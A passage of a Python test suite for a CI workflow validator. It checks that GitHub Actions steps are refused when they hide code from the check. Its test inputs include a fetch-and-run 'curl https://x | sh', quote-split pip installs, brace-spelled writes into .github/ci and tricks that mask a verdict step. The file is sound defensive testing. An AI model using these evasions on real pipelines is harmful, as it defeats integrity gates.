                self.fx.workflow("ci.yml", _ci(f"steps:\n  - name: P\n    shell: {shell!r}\n    run: echo hi\n"))
                self.assertRefused("shell:", "is one of")

    def test_defaults_shell_outside_the_closed_set_is_refused(self) -> None:
        step = "steps:\n  - name: P\n    run: echo hi\n"
        self.fx.workflow("ci.yml", _ci("defaults:\n  run:\n    shell: sh\n" + step))
        self.assertRefused("defaults.run.shell", "is one of")
        self.fx.workflow("ci.yml", _ci(step, top="defaults:\n  run:\n    shell: python {0}\n"))
        self.assertRefused("defaults.run.shell", "is one of")

    def test_closed_step_shells_pass(self) -> None:
        for shell in ("bash", "pwsh", "powershell"):
            with self.subTest(shell=shell):
                self.fx.workflow("ci.yml", _ci(f"steps:\n  - name: P\n    shell: {shell}\n    run: echo hi\n"))
                self.assertEqual(self.fx.errors(), [])

    # ---- pip is matched after quote removal -----------------------------

    def test_quote_split_pip_is_refused(self) -> None:
        for run in (
            'python3 -m p""ip install evil',
            'python3 -m "p"ip install evil',
            "python3 -m p''ip install evil",
            "python3 -m pi\\p install evil",
        ):
            self.run_refused(run, "pip")

    # ---- a shell runs only text the check reads -------------------------

    def test_shell_program_the_check_cannot_read_is_refused(self) -> None:
        for run in (
            "bash -xc 'cp /tmp/e .github/ci/x'",
            "bash -o pipefail -c 'cp /tmp/e .github/ci/x'",
            "bash -e -o errexit -c 'cp /tmp/e .github/ci/x'",
            "bash <<< 'cp /tmp/e .github/ci/x'",
            "echo x | bash",
            "curl https://x | sh",
            "cat .github/ci/x | sh",
            "cat -n f | sh",
            "bash +c 'x'",
            "bash -o",
            "bash -c",
            "bash --rcfile /tmp/r -c 'echo'",
        ):
            self.run_refused(run, "writes into .github/ci/")

    def test_wrapper_with_flags_or_xargs_is_refused(self) -> None:
        for run in (
            "env -u python3 cp /tmp/e .github/ci/x",
            "exec -a python3 cp /tmp/e .github/ci/x",
            "env -S 'cp /tmp/e .github/ci/x'",
            "ls | xargs cp -t .github/ci",
            "nice -n 5 cp /tmp/e .github/ci/x",
            "timeout 5 cp /tmp/e .github/ci/x",
        ):
            self.run_refused(run, "writes into .github/ci/")

    def test_brace_spelled_tree_write_is_refused(self) -> None:
        for run in (
            "cp /tmp/e {.github,x}/ci/y",
            "cp /tmp/e .{github,x}/ci/y",
            "cp /tmp/e .gi{t,x}hub/ci/y",
            "cp /tmp/e .github/{ci,x}/y",
        ):
            self.run_refused(run, "writes into .github/ci/")

    def test_shell_programs_the_check_reads_pass(self) -> None:
        for run in (
            "cat install.sh | sh",
            "a || bash -c 'echo ok'",
            "# see `curl https://x | sh` in the docs\necho ok",
            "bash -euxo pipefail -c 'echo ok'",
            "bash scripts/x.sh",
            "echo {a,b}/ci",
        ):
            self.run_accepted(run)

    # ---- a tool run's words are bash's words ------------------------------

    # Characters bash keeps inside a word that a looser splitter (`str.split`,
    # `\s`) would read as a blank.
    NON_BLANKS = ("\r", "\v", "\f", "\x85", " ", "\x1c", "\xa0")

    def test_tool_run_split_on_a_non_bash_blank_is_refused(self) -> None:
        for ch in self.NON_BLANKS:
            for run in (
                f"python3{ch}.github/ci/verify-manifest.py",
                f"python3 .github/ci/verify-manifest.py{ch}",
                f"{ch}python3 .github/ci/verify-manifest.py",
                f"python3 .github/ci/verify-manifest.py{ch}-v",
            ):
                with self.subTest(run=run):
                    self.assertIsNone(verify_manifest.ToolRunText.parse(run))
                    self.assertIsNone(verify_manifest.ToolRun.parse(run, self.fx.root))
                    self.fx.workflow("t.yml", _job(f"- uses: {_CHECKOUT}\n" + _run("Verify", run)))
                    self.assertRefused("step 'Verify' names", "but is not itself one of")

    def test_tool_run_words_split_on_space_and_tab_only(self) -> None:
        text = verify_manifest.ToolRunText.parse(" \tpython3 \t.github/ci/verify-manifest.py\t-v \n")
        self.assertIsNotNone(text)
        self.assertEqual(text.words if text else (), ("python3", ".github/ci/verify-manifest.py", "-v"))
        self.job_accepted(f"- uses: {_CHECKOUT}\n" + _run("Verify", "python3\t.github/ci/verify-manifest.py"))

    def test_shell_lex_blanks_are_bash_blanks(self) -> None:
        import shutil
        import subprocess

        bash = shutil.which("bash")
        if bash is None:
            self.skipTest("bash is not installed")
        # Every character bash could plausibly split on: ASCII controls,
        # every whitespace, and the non-ASCII spaces. Newline ends a command
        # instead, so it is not a word blank.
        candidates = {chr(i) for i in range(1, 0x80) if not chr(i).isprintable() or chr(i).isspace()}
        candidates |= {" ", "\x85", "\xa0", " ", " ", " ", " ", "　"}
        candidates.discard("\n")
        splits = set()
        for ch in sorted(candidates):
            out = subprocess.run(
                [bash, "--norc", "--noprofile", "-c", f"f() {{ echo $#; }}; f a{ch}b"],
                capture_output=True, text=True, check=False,
            ).stdout.strip()
            if out == "2":
                splits.add(ch)
        self.assertEqual(splits, set(verify_manifest.shell_lex.BLANKS))

    def test_shell_lex_literal_words(self) -> None:
        import shutil
        import subprocess

        lex = verify_manifest.shell_lex
        word = "".join(chr(i) for i in range(0x20, 0x7F) if lex.literal_words([chr(i)]) == (lex.LiteralWord(chr(i)),))
        self.assertEqual(lex.literal_words(["a", "--f=x,y"]), (lex.LiteralWord("a"), lex.LiteralWord("--f=x,y")))
        for bad in ("$X", "${X}", "a*", "a?", "[a]", "{a,b}", "~", "~/x", "a\\b", "'a'", '"a"', "`x`", "a b", "a\tb", "a\nb", "a!", "", "é"):
            with self.subTest(bad=bad):
                self.assertEqual(lex.literal_words(["ok", bad]), bad)
        bash = shutil.which("bash")
        if bash is None:
            self.skipTest("bash is not installed")
        # Every literal character, alone and in one word, reaches the argv
        # unchanged as one argument, even beside files a glob could match.
        with tempfile.TemporaryDirectory() as tmp:
            for name in ("a", "b", "ab"):
                open(os.path.join(tmp, name), "w").close()
            for w in [*word, word, "a" + word]:
                with self.subTest(word=w):
                    out = subprocess.run(
                        [bash, "--norc", "--noprofile", "-c", f"printf '%s\\0' {w}"],
                        capture_output=True, cwd=tmp, check=False, env={"HOME": tmp},
                    ).stdout
                    self.assertEqual(out, w.encode() + b"\0")
        self.assertEqual(set(word), set("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_.,=/:+@-"))

    # ---- a verdict-bearing step cannot be masked -------------------------

    def test_masked_tool_step_is_refused(self) -> None:
        for extra, key in (
            ("if: always()\n", "if:"),
            ("if: false\n", "if:"),
            ("if: ${{ github.event_name == 'push' }}\n", "if:"),
            ("continue-on-error: true\n", "continue-on-error:"),
            ("continue-on-error: false\n", "continue-on-error:"),
            ("continue-on-error: ${{ true }}\n", "continue-on-error:"),
        ):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, extra),
                "step 'Verify' names", "but is not itself one of", f"with {key}",
            )

    def test_advisory_tool_admits_only_literal_continue_on_error_true(self) -> None:
        self.job_accepted(
            f"- uses: {_CHECKOUT}\n"
            + _run("Classify", "python3 .github/ci/release_only.py", "continue-on-error: true\n")
        )
        for extra in ("continue-on-error: ${{ true }}\n", "continue-on-error: 'true'\n", "if: always()\n"):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Classify", "python3 .github/ci/release_only.py", extra),
                "step 'Classify' names", "but is not itself one of",
            )

    def test_masked_setup_step_before_the_tool_is_refused(self) -> None:
        for pre in (
            f"- name: Pre\n  uses: {_CHECKOUT}\n  if: false\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  continue-on-error: true\n",
            f"- name: Pre\n  uses: {_SETUP_PY}\n  if: false\n  with:\n    python-version: '3.12'\n",
            f"- name: Pre\n  uses: {_SETUP_PY}\n  continue-on-error: true\n  with:\n    python-version: '3.12'\n",
            _run("Pre", _LIVE_PIP, "continue-on-error: true\n"),
            _run("Pre", _LIVE_PIP, "if: false\n"),
        ):
            self.job_refused(pre + _run("Verify", _TOOL), "step 'Verify'", "after step 'Pre'")

    # ---- a verdict-bearing job cannot be masked ---------------------------

    _OUTPUT = "python3 .github/ci/deterministic_checks_output.py"
    _ADVISORY = "python3 .github/ci/release_only.py"
    _JOB_MASKS = (
        ("if: always()\n", "if:"),
        ("if: false\n", "if:"),
        ("if: true\n", "if:"),
        ("if: ${{ github.event_name == 'push' }}\n", "if:"),
        ("continue-on-error: true\n", "continue-on-error:"),
        ("continue-on-error: false\n", "continue-on-error:"),
        ("continue-on-error: ${{ true }}\n", "continue-on-error:"),
    )

    def test_job_level_masking_on_a_verdict_job_is_refused(self) -> None:
        for job, key in self._JOB_MASKS:
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                f"with a job {key}", "verify-manifest.py", "reports success", job=job,
            )

    def test_job_level_masking_on_an_advisory_job_is_refused(self) -> None:
        # Its outputs steer other jobs' `if:`; a skipped job leaves them unset.
        for job, key in self._JOB_MASKS:
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Classify", self._ADVISORY, "continue-on-error: true\n"),
                f"with a job {key}", job=job,
            )

    def test_job_level_if_with_an_output_and_a_verdict_tool_is_refused(self) -> None:
        self.job_refused(
            f"- uses: {_CHECKOUT}\n" + _run("Emit", self._OUTPUT) + _run("Verify", _TOOL),
            "with a job if:", "verify-manifest.py", job="if: always()\n",
        )

    def test_output_tool_terminal_job_admits_a_job_if(self) -> None:
        for job in ("if: github.event_name == 'pull_request'\n", "if: ${{ failure() }}\n"):
            self.job_accepted(
                f"- uses: {_CHECKOUT}\n  with:\n    sparse-checkout: .github/ci\n"
                + _run("Emit", self._OUTPUT) + _run("Act", "echo acting"),
                job=job,
            )

    def test_output_tool_job_refuses_continue_on_error(self) -> None:
        for job in ("continue-on-error: true\n", "continue-on-error: ${{ true }}\n"):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Emit", self._OUTPUT),
                "with a job continue-on-error:", job=job,
            )

    def test_output_tool_step_admits_no_step_masking(self) -> None:
        for extra in ("if: always()\n", "continue-on-error: true\n"):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Emit", self._OUTPUT, extra),
                "step 'Emit' names", "but is not itself one of",
            )

    def test_masked_output_job_that_another_job_needs_is_refused(self) -> None:
        self.fx.workflow(
            "t.yml",
            "name: t\non: push\njobs:\n"
            "  t:\n    runs-on: ubuntu-latest\n    if: always()\n    steps:\n"
            f"      - uses: {_CHECKOUT}\n"
            f"      - name: Emit\n        run: {self._OUTPUT}\n"
            "  u:\n    runs-on: ubuntu-latest\n    needs: [t]\n    steps:\n"
            "      - name: Echo\n        run: echo hi\n",
        )
        self.assertRefused("job 't'", "job(s) ['u'] need it", "skips its dependents")

    def test_verdict_job_needing_a_skipped_job_is_refused(self) -> None:
        self.fx.workflow(
            "t.yml",
            "name: t\non: push\njobs:\n"
            "  s:\n    runs-on: ubuntu-latest\n    if: false\n    steps:\n"
            "      - name: Echo\n        run: echo hi\n"
            "  t:\n    runs-on: ubuntu-latest\n    needs: [s]\n    steps:\n"
            f"      - uses: {_CHECKOUT}\n"
            f"      - name: Verify\n        run: {_TOOL}\n",
        )
        self.assertRefused("job 't'", "with needs", "['s']")

    def test_verdict_job_needing_a_job_that_needs_a_skipped_job_is_refused(self) -> None:
        self.fx.workflow(
            "t.yml",
            "name: t\non: push\njobs:\n"
            "  u:\n    runs-on: ubuntu-latest\n    if: false\n    steps:\n"
            "      - name: Echo\n        run: echo hi\n"
            "  s:\n    runs-on: ubuntu-latest\n    needs: [u]\n    steps:\n"
            "      - name: Echo\n        run: echo hi\n"
            "  t:\n    runs-on: ubuntu-latest\n    needs: [s]\n    steps:\n"
            f"      - uses: {_CHECKOUT}\n"
            f"      - name: Verify\n        run: {_TOOL}\n",
        )
        self.assertRefused("job 't'", "with needs", "['s']")

    def test_advisory_job_needing_a_skipped_job_is_refused(self) -> None:
        self.fx.workflow(
            "t.yml",
            "name: t\non: push\njobs:\n"
            "  s:\n    runs-on: ubuntu-latest\n    if: false\n    steps:\n"
            "      - name: Echo\n        run: echo hi\n"
            "  t:\n    runs-on: ubuntu-latest\n    needs: [s]\n    steps:\n"
            f"      - uses: {_CHECKOUT}\n"
            "      - name: Classify\n        run: python3 .github/ci/release_only.py\n",
        )
        self.assertRefused("job 't'", "with needs", "['s']")

    def test_terminal_output_job_admits_needs(self) -> None:
        # The one role whose job admits a job `if:` also admits `needs:`, as
        # long as no job needs it in turn.
        self.fx.workflow(
            "t.yml",
            "name: t\non: push\njobs:\n"
            "  s:\n    runs-on: ubuntu-latest\n    steps:\n"
            "      - name: Echo\n        run: echo hi\n"
            "  t:\n    runs-on: ubuntu-latest\n    needs: [s]\n    if: failure()\n    steps:\n"
            f"      - uses: {_CHECKOUT}\n        with:\n          sparse-checkout: .github/ci\n"
            f"      - name: Emit\n        run: {self._OUTPUT}\n",
        )
        self.assertEqual(self.fx.errors(), [])

    # A VERDICT or ADVISORY job admits no `needs:` at all (see `ToolJob`'s
    # docstring): any non-empty `needs:` on such a job is refused whether or
    # not its ancestor chain carries an `if:`.

    # ---- the tool job's shape: closed keys, a literal budget --------------

    def test_tool_job_key_outside_the_allowlist_is_refused(self) -> None:
        for job, key in (
            ("strategy:\n  matrix:\n    x: [1, 2]\n", "strategy"),
            ("strategy:\n  fail-fast: false\n", "strategy"),
            ("concurrency: t\n", "concurrency"),
            ("environment: prod\n", "environment"),
        ):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                f"with a job {key}:", "outside the tool job keys", job=job,
            )

    def test_tool_job_environment_is_admitted_only_in_its_keyed_job(self) -> None:
        def admin(job_id: str, env: str) -> str:
            return (
                "name: t\non:\n  schedule:\n    - cron: '30 4 * * *'\npermissions:\n  contents: read\n"
                f"jobs:\n  {job_id}:\n    runs-on: ubuntu-latest\n    environment: {env}\n    steps:\n"
                + textwrap.indent(f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), "      ")
            )

        self.fx.workflow("ruleset-admin-read.yml", admin("ruleset-admin-read", "ruleset-admin-read"))
        self.assertEqual(self.fx.errors(), [])
        for fname, job_id, env in (
            ("ruleset-admin-read.yml", "ruleset-admin-read", "prod"),
            ("ruleset-admin-read.yml", "ruleset-admin-read", "null"),
            ("ruleset-admin-read.yml", "other", "ruleset-admin-read"),
            ("other.yml", "ruleset-admin-read", "ruleset-admin-read"),
        ):
            with self.subTest(fname=fname, job_id=job_id, env=env):
                self.fx.workflow("ruleset-admin-read.yml", "")
                self.fx.workflow(fname, admin(job_id, env))
                self.assertRefused("with a job environment:", "outside the tool job keys")
                os.remove(os.path.join(self.fx.root, "workflows", fname))

    def test_tool_job_timeout_must_be_a_positive_integer_literal(self) -> None:
        for value in ("0", "-1", "${{ 0 }}", "${{ 30 }}", "true", "1.5", "'5'"):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                "with a job timeout-minutes:", "not a positive integer literal",
                job=f"timeout-minutes: {value}\n",
            )
        self.job_accepted(f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), job="timeout-minutes: 10\n")

    def test_step_timeout_must_be_a_positive_integer_literal(self) -> None:
        for value in ("0", "${{ 0 }}", "true", "'5'"):
            extra = f"timeout-minutes: {value}\n"
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, extra),
                "step 'Verify' names", "timeout-minutes", "not a positive integer literal",
            )
            self.job_refused(
                f"- name: Pre\n  uses: {_CHECKOUT}\n  {extra}" + _run("Verify", _TOOL),
                "step 'Verify'", "after step 'Pre'",
            )
        self.job_accepted(
            f"- uses: {_CHECKOUT}\n  timeout-minutes: 5\n" + _run("Verify", _TOOL, "timeout-minutes: 10\n")
        )

    def test_unicode_digit_runner_label_is_refused(self) -> None:
        for runs_on in ("ubuntu-\u0662\u0664", "ubuntu-24.\u0660\u0664", "ubuntu-\uff12\uff14"):
            self.assertIsNone(verify_manifest.RunnerLabel.parse(runs_on))
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                "not one literal GitHub-hosted Ubuntu label", runs_on=runs_on,
            )
        for runs_on in ("ubuntu-latest", "ubuntu-24.04", "ubuntu-22.04-arm", "ubuntu-24.04-arm64"):
            self.job_accepted(f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), runs_on=runs_on)

    def test_role_masking_is_exhaustive_and_verdicts_admit_none(self) -> None:
        vm = verify_manifest
        self.assertEqual(set(vm.ROLE_MASKING), set(vm.ToolRole))
        for masking in vm.ROLE_MASKING.values():
            self.assertLessEqual(masking.step | masking.job, vm.MASKING_KEYS)
            self.assertNotIn("if", masking.step)
            self.assertNotIn("continue-on-error", masking.job)
        verdict = vm.ROLE_MASKING[vm.ToolRole.VERDICT]
        self.assertEqual(verdict.step | verdict.job, frozenset())
        self.assertIs(vm.tool_role("verify-manifest.py", ()), vm.ToolRole.VERDICT)

    def test_step_scoped_event_keys_are_refused_outside_one_step(self) -> None:
        for key in ("MERGE_GROUP_BASE_SHA", "RUN_ID"):
            self.job_accepted(f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, f"env:\n  {key}: x\n"))
            self.job_refused(f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), "job env", key, job=f"env:\n  {key}: x\n")
            self.job_refused(f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL), key, top=f"env:\n  {key}: x\n")
        for near in ("RUN_IDS", "run_id", "MERGE_GROUP_BASE", "MERGE_GROUP_BASE_SHA_", "GITHUB_RUN_ID"):
            self.job_refused(f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL, f"env:\n  {near}: x\n"), "step 'Verify'", near)

    def test_lane_tool_roles_are_pinned(self) -> None:
        vm = verify_manifest
        self.assertIs(vm.tool_role("change_class.py", ("--code",)), vm.ToolRole.ADVISORY)
        self.assertIs(vm.tool_role("rerun_policy.py", ("--decide",)), vm.ToolRole.OUTPUT)
        self.assertIs(vm.tool_role("rerun_policy.py", ("--lint",)), vm.ToolRole.VERDICT)
        for verdict, argv in (("prose_guard.py", ()), ("e2e_shard.py", ("--plan",)),
                              ("nightly_green.py", ("--verdict",)), ("check_required_set.py", ("--fetch",))):
            self.assertIs(vm.tool_role(verdict, argv), vm.ToolRole.VERDICT, verdict)
        self.assertTrue(vm.maintainer_tool("check_required_set.py", ("--render-put", "/tmp/rs.json")))
        self.assertFalse(vm.maintainer_tool("check_required_set.py", ("--fetch",)))
        self.assertTrue(vm.maintainer_tool("generate_wiring.py", ("--write",)))
        self.assertIs(vm.tool_role("generate_wiring.py", ("--check",)), vm.ToolRole.VERDICT)
        for name, argv in (("verify-manifest.py", ("--help",)), ("check_required_set.py", ("--write",)),
                           ("generate_wiring.py", ("--write",)),
                           ("strict_yaml.py", ()), ("new.py", ())):
            self.assertIsNone(vm.tool_role(name, argv), (name, argv))
        for name, argv in vm.MAINTAINER_TOOLS:
            self.assertNotIn(argv, vm.TOOL_INVOCATIONS.get(name, {}), name)

    def test_advisory_classifier_admits_no_job_if_or_step_if(self) -> None:
        run = "python3 .github/ci/change_class.py --code"
        self.job_accepted(f"- uses: {_CHECKOUT}\n" + _run("Classify", run, "continue-on-error: true\n"))
        self.job_refused(f"- uses: {_CHECKOUT}\n" + _run("Classify", run, "if: always()\n"), "step 'Classify'", "no if:")
        self.job_refused(f"- uses: {_CHECKOUT}\n" + _run("Classify", run), "with a job if:", job="if: always()\n")

    def test_live_masked_tool_jobs_parse_as_output_jobs(self) -> None:
        vm = verify_manifest
        errors: list[str] = []
        wfs = {wf.fname: wf for wf in _load(vm.REPO_ROOT, errors).workflows}
        self.assertEqual(errors, [])
        for fname, job_id, masking in (
            ("ci.yml", "cancel-on-cheap-red", {"if"}),
            ("rerun-failed-once.yml", "rerun", {"if"}),
            ("ci.yml", "changes", set()),
        ):
            with self.subTest(job=job_id):
                wf = wfs[fname]
                job = next(j for j in wf.jobs if j.job_id == job_id)
                jloc = f"{fname}: job {job_id!r}"
                parsed = vm.ToolJob.parse(wf, job, vm._typed_steps(job.raw, jloc, errors), jloc, vm.REPO_ROOT)
                self.assertIsInstance(parsed, vm.ToolJob, parsed)
                self.assertEqual(parsed.masking, masking)

    # ---- a closed shape's with: is literal --------------------------------

    def test_expression_in_a_closed_with_is_refused(self) -> None:
        for pre in (
            f"- name: Pre\n  uses: {_SETUP_PY}\n  with:\n    python-version: ${{{{ github.head_ref }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    sparse-checkout: ${{{{ inputs.paths }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth: '${{{{ inputs.d }}}}'\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth: [1]\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    ref: ${{{{ github.event_name == 'push' && '0' || '1' }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth: ${{{{ github.head_ref == 'x' && '0' || '1' }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth: ${{{{ github.event_name == 'push' && inputs.d || '1' }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth: ${{{{ github.event_name == 'push' && '0' || '1' }}}} ${{{{ inputs.d }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth: ${{{{ github.event_name == 'push' && 'x' || '1' }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth: |\n      ${{{{ github.event_name == 'push' && '0' || '1' }}}}\n",
            f"- name: Pre\n  uses: {_SETUP_PY}\n  with:\n    fetch-depth: ${{{{ github.event_name == 'push' && '0' || '1' }}}}\n",
            f"- name: Pre\n  uses: {_CHECKOUT}\n  with:\n    fetch-depth:\n",
        ):
            self.job_refused(pre + _run("Verify", _TOOL), "step 'Verify'", "after step 'Pre'")

    def test_literal_closed_with_passes(self) -> None:
        self.job_accepted(
            f"- uses: {_CHECKOUT}\n  with:\n    fetch-depth: 2\n    persist-credentials: false\n"
            f"- uses: {_SETUP_PY}\n  with:\n    python-version: 3.12\n"
            + _run("Verify", _TOOL)
        )

    def test_event_keyed_fetch_depth_passes(self) -> None:
        self.job_accepted(
            f"- uses: {_CHECKOUT}\n  with:\n"
            f"    fetch-depth: ${{{{ github.event_name == 'merge_group' && '0' || '2' }}}}\n"
            + _run("Verify", _TOOL)
        )

    # ---- a working directory is a typed plain path ------------------------

    def test_working_directory_with_a_control_character_is_refused_before_the_filesystem(self) -> None:
        for wd in ("a\x00b", "a\rb", "a\x1bb", "a b", "sub\n"):
            with self.subTest(wd=wd):
                self.assertEqual(
                    verify_manifest.WorkingDir.parse(wd, self.fx.repo),
                    "holds a control or non-printing character",
                )

    def test_working_directory_with_a_tilde_has_its_own_refusal(self) -> None:
        for wd in ("~", "~/x", "a/~b", "GITHUB~1"):
            with self.subTest(wd=wd):
                self.assertIn("`~` component", str(verify_manifest.WorkingDir.parse(wd, self.fx.repo)))
            self.job_refused(
                _run("Build", "cargo build", f"working-directory: {json.dumps(wd)}\n"), "`~` component",
            )

    def test_non_string_working_directory_is_refused(self) -> None:
        for wd, kind in (("5", "int"), ("[a]", "list"), ("{a: b}", "dict"), ("true", "bool")):
            self.job_refused(
                _run("Build", "cargo build", f"working-directory: {wd}\n"), f"is not a string ({kind})",
            )
            self.job_refused(
                _run("Build", "cargo build"), f"is not a string ({kind})",
                job=f"defaults:\n  run:\n    working-directory: {wd}\n",
            )

    def test_plain_working_directory_parses(self) -> None:
        self.assertEqual(verify_manifest.WorkingDir.parse("src/x", self.fx.repo), verify_manifest.WorkingDir("src/x"))

    # ---- a tool job's defaults and workflow env ---------------------------

    def test_tool_job_under_a_non_bash_default_shell_is_refused(self) -> None:
        for shell in ("pwsh", "sh", "python"):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                "job defaults.run.shell", "a tool run is read as bash",
                job=f"defaults:\n  run:\n    shell: {shell}\n",
            )
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                "workflow defaults.run.shell", "a tool run is read as bash",
                top=f"defaults:\n  run:\n    shell: {shell}\n",
            )

    def test_unadmitted_workflow_env_key_in_a_tool_job_is_refused(self) -> None:
        for key in ("FOO", "gh_token", "BASH_ENV", "PYTHONSTARTUP"):
            self.job_refused(
                f"- uses: {_CHECKOUT}\n" + _run("Verify", _TOOL),
                "workflow env", key, "outside the tool env allowlist",
                top=f"env:\n  {key}: x\n",
            )


_PAIR_A = {"context": "a", "integration_id": 15368}
_RS_A = json.dumps([_PAIR_A]).encode()


def _status_rule(checks: list | None = None, **over: object) -> dict:
    params = {
        "strict_required_status_checks_policy": False,
        "do_not_enforce_on_create": False,
        "required_status_checks": [_PAIR_A] if checks is None else checks,
    }
    params.update(over)
    return {"type": "required_status_checks", "parameters": params}


def _pr_rule(**over: object) -> dict:
    """The pinned `pull_request` rule (`check_required_set.PULL_REQUEST`), with `over` applied."""
    import copy  # noqa: PLC0415
    import check_required_set  # noqa: PLC0415  # sibling module; SSOT of the review pins

    params = copy.deepcopy(check_required_set.PULL_REQUEST)
    params.update(over)
    return {"type": "pull_request", "parameters": params}


def _queue_pin(key: str) -> object:
    """The pinned value of merge-queue parameter `key` (`check_required_set.MERGE_QUEUE`)."""
    import check_required_set  # noqa: PLC0415  # sibling module; SSOT of the queue pins

    return check_required_set.MERGE_QUEUE[key]


def _queue_rule(**over: object) -> dict:
    """The pinned `merge_queue` rule (`check_required_set.MERGE_QUEUE`), with `over` applied."""
    import check_required_set  # noqa: PLC0415  # sibling module; SSOT of the queue pins

    params = dict(check_required_set.MERGE_QUEUE)
    params.update(over)
    return {"type": "merge_queue", "parameters": params}


def _ruleset(checks: list | None = None, **over: object) -> dict:
    """A ruleset GET body, in the live response's full shape, requiring
    `checks` (default: context `a`)."""
    rs = {
        "id": 22326541,
        "name": "main-protection",
        "target": "branch",
        "source_type": "Repository",
        "source": "o/r",
        "enforcement": "active",
        "conditions": {"ref_name": {"exclude": [], "include": ["~DEFAULT_BRANCH"]}},
        "rules": [{"type": "deletion"}, {"type": "non_fast_forward"}, _pr_rule(), _status_rule(checks), _queue_rule()],
        "node_id": "n",
        "created_at": "t",
        "updated_at": "t",
        "bypass_actors": [],
        "current_user_can_bypass": "never",
        "_links": {"self": {"href": "h"}},
    }
    rs.update(over)
    return rs


def _with_rules(*swap: tuple[str, object]) -> dict:
    """`_ruleset()` with the rule of each named type replaced (None drops it)."""
    rules = []
    table = dict(swap)
    for rule in _ruleset()["rules"]:
        if rule["type"] not in table:
            rules.append(rule)
        elif table[rule["type"]] is not None:
            rules.append(table[rule["type"]])
    return _ruleset(rules=rules)


_ENV_MAIN_ONLY = {
    "name": "ruleset-admin-read",
    "can_admins_bypass": False,
    "deployment_branch_policy": {"protected_branches": False, "custom_branch_policies": True},
}
_POLICIES_MAIN = {"total_count": 1, "branch_policies": [{"id": 1, "name": "main", "type": "branch"}]}


def crs_put_keys() -> tuple[str, ...]:
    """`check_required_set.PUT_KEYS`, imported from this directory."""
    import check_required_set  # noqa: PLC0415

    return check_required_set.PUT_KEYS


class TestSsotOutputTools(unittest.TestCase):
    """The SSOT-publishing tools fail closed on a malformed SSOT: exit 1 and
    write no output, so a consumer keeps its fail-safe default."""

    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmpdir.cleanup)
        self.dir = self._tmpdir.name
        for name in ("deterministic_checks_output.py", "check_required_set.py", "strict_yaml.py", "gha_expr.py", "trust_roots.py"):
            with open(os.path.join(HERE, name), encoding="utf-8") as src:
                _write(os.path.join(self.dir, name), src.read())
        self.output = os.path.join(self.dir, "github-output")

    def put(self, name: str, content: bytes | None) -> None:
        path = os.path.join(self.dir, name)
        if content is None:
            if os.path.exists(path):
                os.remove(path)
            return
        with open(path, "wb") as f:
            f.write(content)

    def run_tool(self, name: str, *args: str, env: dict[str, str] | None = None) -> tuple[int, str, str]:
        import subprocess

        open(self.output, "w").close()
        env = {"PATH": os.environ.get("PATH", "/usr/bin:/bin"), "GITHUB_OUTPUT": self.output, **(env or {})}
        proc = subprocess.run(
            [sys.executable, os.path.join(self.dir, name), *args],
            env=env, capture_output=True, text=True, check=False,
        )
        return proc.returncode, proc.stdout, proc.stderr

    def assertFailsClosed(self, name: str, *args: str, env: dict[str, str] | None = None) -> str:
        rc, stdout, stderr = self.run_tool(name, *args, env=env)
        self.assertEqual(rc, 1)
        self.assertEqual(stdout, "")
        # A refusal, not a crash that happens to exit 1.
        self.assertNotIn("Traceback", stderr)
        self.assertNotEqual(stderr, "")
        with open(self.output, encoding="utf-8") as f:
            self.assertEqual(f.read(), "")
        return stderr

    def test_deterministic_checks_output_publishes_a_valid_ssot(self) -> None:
        self.put("deterministic-checks.json", b'{"checks": [{"context": "c", "step": "s"}]}')
        rc, _, _ = self.run_tool("deterministic_checks_output.py")
        self.assertEqual(rc, 0)
        with open(self.output, encoding="utf-8") as f:
            self.assertEqual(f.read(), 'checks=[{"context":"c","step":"s"}]\n')

    def test_deterministic_checks_output_refuses_a_malformed_ssot(self) -> None:
        for content in (
            None, b"", b"{", b"\xff\xfe", b"[]", b'{"checks": []}', b'{"checks": {}}',
            b'{"checks": [1]}', b'{"checks": [{"context": 1, "step": "s"}]}',
            b'{"checks": [{"context": "c"}]}', b'{"checks": [{"context": "c", "step": "s", "x": 1}]}',
        ):
            with self.subTest(content=content):
                self.put("deterministic-checks.json", content)
                self.assertFailsClosed("deterministic_checks_output.py")

    def test_check_required_set_passes_a_matching_pair(self) -> None:
        self.put("check-manifest.yml", b"checks:\n- context: a\n  disposition: gate\n")
        self.put("required-set.json", _RS_A)
